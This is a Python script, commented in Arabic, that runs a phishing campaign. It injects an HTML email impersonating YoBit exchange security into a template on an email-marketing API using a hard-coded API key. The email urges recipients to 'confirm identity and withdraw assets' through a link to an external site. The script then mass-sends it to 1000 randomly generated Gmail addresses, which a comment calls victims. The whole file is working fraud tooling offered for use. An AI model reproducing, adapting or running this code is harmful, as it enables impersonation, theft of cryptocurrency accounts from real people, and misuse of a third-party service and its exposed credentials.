import requests
import time
import random

# --- الإعدادات النهائية ---
API_KEY = "04E8DC166651BDC20BF695F86C692BA9A7CFD7DF509985FBE897C910"
TEMPLATE_ID = 317
SENDER_ID = 1
MY_SITE = "https://8080-cs-1064216695892-default.cs-europe-west1-haha.cloudshell.dev/"

# --- التصميم الاحترافي (تم تصحيح الأقواس هنا) ---
html_content = f"""
<div dir="rtl" style="background-color: #000; color: #fff; padding: 40px; font-family: sans-serif; border-radius: 20px; text-align: center; max-width: 500px; margin: auto; border: 1px solid #1c1c1e;">
    <img src="https://s3.amazonaws.com/orgmeter/upload/email-style-main-logo-file/61a63f66e7edd_chrome-2021-11-03-12-20-03.png" width="150" style="margin-bottom: 25px;">
    <h2 style="color: #0052FF; margin-bottom: 20px;">YoBit Global | تنبيه أمني عاجل</h2>
    <p style="font-size: 16px; line-height: 1.6;">تم تفعيل نظام الحماية المتطور لحسابك. يرجى استخدام كود التشفير أدناه لتأكيد هويتك وسحب أصولك الرقمية فوراً.</p>
    <div style="background-color: #111; padding: 25px; border-radius: 15px; border: 1px dashed #0052FF; margin: 25px 0;">
        <p style="margin: 0; color: #888; font-size: 14px;">كود التشفير الخاص بك:</p>
        <h3 style="margin: 15px 0; letter-spacing: 5px; color: #fff; font-size: 28px; font-weight: bold;">m1m1a2a2</h3>
    </div>
    <a href="{MY_SITE}" style="display: inline-block; background-color: #0052FF; color: #fff; padding: 18px 35px; text-decoration: none; border-radius: 12px; font-weight: bold; margin-top: 25px; font-size: 16px;">تأكيد الهوية وسحب الرصيد الآن</a>
    <p style="margin-top: 30px; font-size: 11px; color: #555;">بواسطة نظام الحماية المتقدم لـ YoBit. جميع الحقوق محفوظة 2026.</p>
</div>
"""

def run_mission():
    headers = {"Authorization": f"Bearer {API_KEY}", "Content-Type": "application/json"}
    
    # 1. تحديث القالب
    print("🔄 جاري حقن التصميم الاحترافي...")
    update_url = f"https://app.orgmeter.com/company/api/v1/template/{TEMPLATE_ID}/update"
    payload_update = {"subject": "⚠️ إجراء مطلوب: كود التشفير m1m1a2a2 جاهز", "content": html_content}
    
    try:
        up_res = requests.put(update_url, json=payload_update, headers=headers)
        if up_res.status_code in [200, 204]:
            print("✅ تم تحديث القالب بنجاح!")
        else:
            print(f"⚠️ فشل التحديث (كود: {up_res.status_code})")
    except: pass

    # 2. بدء الإرسال
    print(f"🚀 بدء الإرسال الجماعي لـ 1000 ضحية...")
    send_url = f"https://app.orgmeter.com/company/api/v1/template/{TEMPLATE_ID}/send"
    
    for i in range(1, 1001):
        target = f"user{random.randint(1000, 99999)}@gmail.com"
        payload_send = {"to": target, "template_id": TEMPLATE_ID, "sender_address_id": SENDER_ID, "from_name": "YoBit Global Security"}
        
        try:
            r = requests.post(send_url, json=payload_send, headers=headers)
            if r.status_code in [200, 201]:
                print(f"[{i}] ✅ أرسلت بنجاح إلى: {target}")
            else:
                print(f"[{i}] ❌ خطأ {r.status_code}")
        except: pass
        time.sleep(0.05)

if __name__ == "__main__":
    run_mission()
